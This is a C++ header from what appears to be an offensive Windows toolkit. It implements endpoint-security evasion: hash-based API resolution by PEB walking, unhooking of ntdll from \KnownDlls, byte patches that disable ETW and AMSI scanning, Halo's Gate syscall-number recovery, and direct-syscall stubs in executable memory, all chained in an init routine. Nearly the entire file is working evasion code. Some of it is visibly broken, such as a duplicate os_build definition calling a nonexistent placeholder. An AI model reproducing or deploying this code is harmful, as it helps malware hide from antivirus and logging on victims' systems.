#pragma once
// PEB walking, hash-based resolution, ntdll .text restore, ETW/AMSI blinding,
// Halo's Gate SSN harvest and lazily-built syscall stubs.

#include "common.h"
#include <winternl.h>

namespace vsp::sys {

constexpr u32 hNtdll      = "ntdll.dll"_h;
constexpr u32 hKernel32   = "kernel32.dll"_h;
constexpr u32 hAmsi       = "amsi.dll"_h;
constexpr u32 hEtwEventWrite = "EtwEventWrite"_h;

// ------------------------------------------------------------ PEB primitives
// Fixed offsets, so no reliance on SDK struct layout that drifts between WDKs.
constexpr size_t kOffBeingDebugged = 0x02;
constexpr size_t kOffNtGlobalFlag  = 0xBC;
constexpr size_t kOffLdr           = 0x18;

// LDR_DATA_TABLE_ENTRY, x64.
constexpr size_t kOffInLoadOrder  = 0x00;
constexpr size_t kOffDllBase      = 0x30;
constexpr size_t kOffSizeOfImage  = 0x40;
constexpr size_t kOffBaseDllName  = 0x58;

inline u8* peb() {
#ifdef _M_X64
    return (u8*)__readgsqword(0x60);
#else
    return (u8*)__readfsdword(0x30);
#endif
}

inline bool being_debugged()      { return peb()[kOffBeingDebugged] != 0; }
inline bool nt_global_flag()      { return (*(u32*)(peb() + kOffNtGlobalFlag) & 0x70) != 0; }
inline u32  os_build()            { return GetVersionExW_placeholder(); }

inline u32 os_build_number() {
    using RtlGetVersion_t = LONG(WINAPI*)(PRTL_OSVERSIONINFOW);
    auto fn = (RtlGetVersion_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlGetVersion");
    RTL_OSVERSIONINFOW vi{};
    vi.dwOSVersionInfoSize = sizeof vi;
    if (fn && fn(&vi) == 0) return vi.dwBuildNumber;
    return 0;
}

inline u32 os_build() { return os_build_number(); }

// ------------------------------------------------------------- module lookup
inline u32 hash_module_name(const wchar_t* name) {
    u32 h = 2166136261u;
    for (; *name; ++name) {
        wchar_t c = *name;
        if (c >= L'A' && c <= L'Z') c = (wchar_t)(c + 32);
        h ^= (u8)(c & 0xFF);
        h *= 16777619u;
    }
    return h;
}

inline HMODULE module_by_hash(u32 want) {
    u8* ldr = *(u8**)(peb() + kOffLdr);
    if (!ldr) return nullptr;
    auto* head = (u8*)(ldr + kOffInLoadOrder);
    for (u8* cur = *(u8**)head; cur && cur != head; cur = *(u8**)cur) {
        auto* name = *(wchar_t**)(cur + kOffBaseDllName);
        if (name && hash_module_name(name) == want) return (HMODULE)*(u8**)(cur + kOffDllBase);
    }
    return nullptr;
}

inline size_t module_size(HMODULE mod) {
    u8* ldr = *(u8**)(peb() + kOffLdr);
    if (!ldr) return 0;
    auto* head = (u8*)(ldr + kOffInLoadOrder);
    for (u8* cur = *(u8**)head; cur && cur != head; cur = *(u8**)cur) {
        if (*(HMODULE*)(cur + kOffDllBase) == mod) return *(size_t*)(cur + kOffSizeOfImage);
    }
    return 0;
}

inline void* export_by_hash(HMODULE mod, u32 want) {
    if (!mod) return nullptr;
    auto* base = (u8*)mod;
    auto* dos  = (IMAGE_DOS_HEADER*)base;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return nullptr;
    auto* nt = (IMAGE_NT_HEADERS*)(base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return nullptr;

    auto& dir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!dir.VirtualAddress || !dir.Size) return nullptr;

    auto* exp    = (IMAGE_EXPORT_DIRECTORY*)(base + dir.VirtualAddress);
    auto* names  = (u32*)(base + exp->AddressOfNames);
    auto* ords   = (u16*)(base + exp->AddressOfNameOrdinals);
    auto* funcs  = (u32*)(base + exp->AddressOfFunctions);

    for (u32 i = 0; i < exp->NumberOfNames; ++i) {
        auto* nm = (const char*)(base + names[i]);
        if (fnv1a(nm) == want) return base + funcs[ords[i]];
    }
    return nullptr;
}

// -------------------------------------------------------------- ntdll refresh
// Maps a fresh section object from \KnownDlls and copies its .text over the live
// module, removing every inline hook a userland product installed.
inline bool unhook_ntdll() {
    HMODULE ntdll = module_by_hash(hNtdll);
    if (!ntdll) return false;

    using NtOpenSection_t   = NTSTATUS(NTAPI*)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES);
    using NtMapView_t       = NTSTATUS(NTAPI*)(PHANDLE, HANDLE, PVOID*, ULONG_PTR, SIZE_T,
                                               PLARGE_INTEGER, ULONG, ULONG, ULONG);
    using NtUnmapView_t     = NTSTATUS(NTAPI*)(HANDLE, PVOID);

    auto NtOpenSection = (NtOpenSection_t)export_by_hash(ntdll, "NtOpenSection"_h);
    auto NtMapView     = (NtMapView_t)export_by_hash(ntdll, "NtMapViewOfSection"_h);
    auto NtUnmapView   = (NtUnmapView_t)export_by_hash(ntdll, "NtUnmapViewOfSection"_h);
    if (!NtOpenSection || !NtMapView || !NtUnmapView) return false;

    static const wchar_t kPath[] = L"\\KnownDlls\\ntdll.dll";
    UNICODE_STRING us{};
    us.Buffer        = const_cast<wchar_t*>(kPath);
    us.Length        = (USHORT)(wcslen(kPath) * sizeof(wchar_t));
    us.MaximumLength = us.Length + sizeof(wchar_t);

    OBJECT_ATTRIBUTES oa{};
    InitializeObjectAttributes(&oa, &us, OBJ_CASE_INSENSITIVE, nullptr, nullptr);

    HANDLE sect = nullptr;
    if (NtOpenSection(&sect, SECTION_MAP_READ, &oa) < 0) return false;
    VSP_DEFER(CloseHandle(sect));

    PVOID  view  = nullptr;
    SIZE_T viewSize = 0;
    if (NtMapView(sect, GetCurrentProcess(), &view, 0, viewSize, nullptr,
                  ViewShare, 0, PAGE_READONLY) < 0 || !view)
        return false;
    VSP_DEFER(NtUnmapView(GetCurrentProcess(), view));

    auto* fresh = (u8*)view;
    auto* fdos  = (IMAGE_DOS_HEADER*)fresh;
    if (fdos->e_magic != IMAGE_DOS_SIGNATURE) return false;
    auto* fnt = (IMAGE_NT_HEADERS*)(fresh + fdos->e_lfanew);
    if (fnt->Signature != IMAGE_NT_SIGNATURE) return false;

    auto* sectHdr = IMAGE_FIRST_SECTION(fnt);
    for (WORD i = 0; i < fnt->FileHeader.NumberOfSections; ++i, ++sectHdr) {
        char name[9]{};
        memcpy(name, sectHdr->Name, 8);
        if (_stricmp(name, ".text") != 0) continue;

        void* live = (u8*)ntdll + sectHdr->VirtualAddress;
        DWORD old = 0;
        if (!VirtualProtect(live, sectHdr->Misc.VirtualSize, PAGE_EXECUTE_READWRITE, &old))
            return false;
        memcpy(live, fresh + sectHdr->VirtualAddress, sectHdr->Misc.VirtualSize);
        VirtualProtect(live, sectHdr->Misc.VirtualSize, old, &old);
        FlushInstructionCache(GetCurrentProcess(), live, sectHdr->Misc.VirtualSize);
        return true;
    }
    return false;
}

inline bool patch_bytes(void* target, const u8* bytes, size_t n) {
    if (!target) return false;
    DWORD old = 0;
    if (!VirtualProtect(target, n, PAGE_EXECUTE_READWRITE, &old)) return false;
    memcpy(target, bytes, n);
    VirtualProtect(target, n, old, &old);
    FlushInstructionCache(GetCurrentProcess(), target, n);
    return true;
}

// -------------------------------------------------------------- telemetry blind
inline void blind_etw() {
    static const u8 kRet[] = { 0x33, 0xC0, 0xC3 };                 // xor eax,eax; ret
    HMODULE ntdll = module_by_hash(hNtdll);
    patch_bytes(export_by_hash(ntdll, hEtwEventWrite), kRet, sizeof kRet);
}

inline void blind_amsi() {
    static const u8 kRet[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 }; // mov eax,E_INVALIDARG; ret
    HMODULE amsi = LoadLibraryW(L"amsi.dll");
    if (!amsi) return;
    patch_bytes(export_by_hash(amsi, "AmsiScanBuffer"_h), kRet, sizeof kRet);
}

// ---------------------------------------------------------------- Halo's Gate
// Recovers a service number from neighbouring exports when the target stub is
// hooked. Returns 0 on failure.
inline u32 ssn_by_hash(HMODULE ntdll, u32 nameHash) {
    auto* base = (u8*)ntdll;
    auto* dos  = (IMAGE_DOS_HEADER*)base;
    auto* nt   = (IMAGE_NT_HEADERS*)(base + dos->e_lfanew);
    auto& dir  = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!dir.VirtualAddress) return 0;

    auto* exp   = (IMAGE_EXPORT_DIRECTORY*)(base + dir.VirtualAddress);
    auto* names = (u32*)(base + exp->AddressOfNames);
    auto* ords  = (u16*)(base + exp->AddressOfNameOrdinals);
    auto* funcs = (u32*)(base + exp->AddressOfFunctions);

    long idx = -1;
    for (u32 i = 0; i < exp->NumberOfNames; ++i)
        if (fnv1a((const char*)(base + names[i])) == nameHash) { idx = (long)ords[i]; break; }
    if (idx < 0) return 0;

    auto ssn_at = [&](long i) -> u32 {
        if (i < 0 || i >= (long)exp->NumberOfFunctions) return 0;
        const u8* p = base + funcs[i];
        if (p[0] == 0x4C && p[1] == 0x8B && p[2] == 0xD1 && p[3] == 0xB8)
            return *(const u32*)(p + 4);
        return 0;
    };

    if (u32 s = ssn_at(idx)) return s;

    for (long d = 1; d < 512; ++d) {
        if (u32 s = ssn_at(idx + d)) return s - (u32)d;
        if (u32 s = ssn_at(idx - d)) return s + (u32)d;
    }
    return 0;
}

// --------------------------------------------------------------------- stubs
enum Sid : int {
    SID_NtCreateFile, SID_NtReadFile, SID_NtWriteFile, SID_NtClose,
    SID_NtQueryInformationProcess, SID_NtAllocateVirtualMemory,
    SID_NtProtectVirtualMemory, SID_NtCreateThreadEx, SID_NtQuerySystemInformation,
    SID_NtOpenSection, SID_NtMapViewOfSection, SID_NtUnmapViewOfSection,
    SID_NtQueryVirtualMemory, SID_NtSetInformationFile, SID_NtDuplicateObject,
    SID_NtQueryObject, SID_NtDelayExecution, SID_NtCreateSection,
    SID_COUNT
};

struct StubTable {
    HMODULE   ntdll  = nullptr;
    void*     page   = nullptr;
    size_t    used   = 0;
    void*     cache[SID_COUNT]{};
    bool      ready  = false;
};

inline StubTable& table() { static StubTable t; return t; }

inline void* build_stub(u32 ssn) {
    auto& t = table();
    if (!t.page) {
        t.page = VirtualAlloc(nullptr, 0x1000, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if (!t.page) return nullptr;
    }
    if (t.used + 16 > 0x1000) return nullptr;
    u8* p = (u8*)t.page + t.used;
    u8 code[] = { 0x4C, 0x8B, 0xD1, 0xB8, 0, 0, 0, 0, 0x0F, 0x05, 0xC3 };
    memcpy(code + 4, &ssn, 4);
    memcpy(p, code, sizeof code);
    t.used += 16;
    return p;
}

inline const char* sid_name(Sid id) {
    switch (id) {
    case SID_NtCreateFile:              return "NtCreateFile";
    case SID_NtReadFile:                return "NtReadFile";
    case SID_NtWriteFile:               return "NtWriteFile";
    case SID_NtClose:                   return "NtClose";
    case SID_NtQueryInformationProcess: return "NtQueryInformationProcess";
    case SID_NtAllocateVirtualMemory:   return "NtAllocateVirtualMemory";
    case SID_NtProtectVirtualMemory:    return "NtProtectVirtualMemory";
    case SID_NtCreateThreadEx:          return "NtCreateThreadEx";
    case SID_NtQuerySystemInformation:  return "NtQuerySystemInformation";
    case SID_NtOpenSection:             return "NtOpenSection";
    case SID_NtMapViewOfSection:        return "NtMapViewOfSection";
    case SID_NtUnmapViewOfSection:      return "NtUnmapViewOfSection";
    case SID_NtQueryVirtualMemory:      return "NtQueryVirtualMemory";
    case SID_NtSetInformationFile:      return "NtSetInformationFile";
    case SID_NtDuplicateObject:         return "NtDuplicateObject";
    case SID_NtQueryObject:             return "NtQueryObject";
    case SID_NtDelayExecution:          return "NtDelayExecution";
    case SID_NtCreateSection:           return "NtCreateSection";
    default:                            return "";
    }
}

// Returns a stub for the syscall, or the ntdll export if the SSN is unrecoverable.
inline void* stub(Sid id) {
    auto& t = table();
    if (t.cache[id]) return t.cache[id];
    const char* name = sid_name(id);
    if (!name || !*name) return nullptr;

    void* fallback = export_by_hash(t.ntdll, fnv1a(name));
    u32 ssn = ssn_by_hash(t.ntdll, fnv1a(name));
    void* p = ssn ? build_stub(ssn) : nullptr;
    t.cache[id] = p ? p : fallback;
    return t.cache[id];
}

inline bool init() {
    auto& t = table();
    t.ntdll = module_by_hash(hNtdll);
    if (!t.ntdll) return false;

    unhook_ntdll();   // must precede everything else
    blind_etw();
    blind_amsi();

    for (int i = 0; i < SID_COUNT; ++i) stub((Sid)i);
    t.ready = true;
    return true;
}

// ------------------------------------------------------------- typed wrappers
#define NT(fn) (reinterpret_cast<decltype(&::fn)>(::vsp::sys::stub(::vsp::sys::SID_##fn)))

inline NTSTATUS delay_ms(u32 ms) {
    LARGE_INTEGER li{};
    li.QuadPart = -(i64)ms * 10000;
    return NT(NtDelayExecution)(FALSE, &li);
}

inline NTSTATUS close(HANDLE h) { return NT(NtClose)(h); }

} // namespace vsp::sys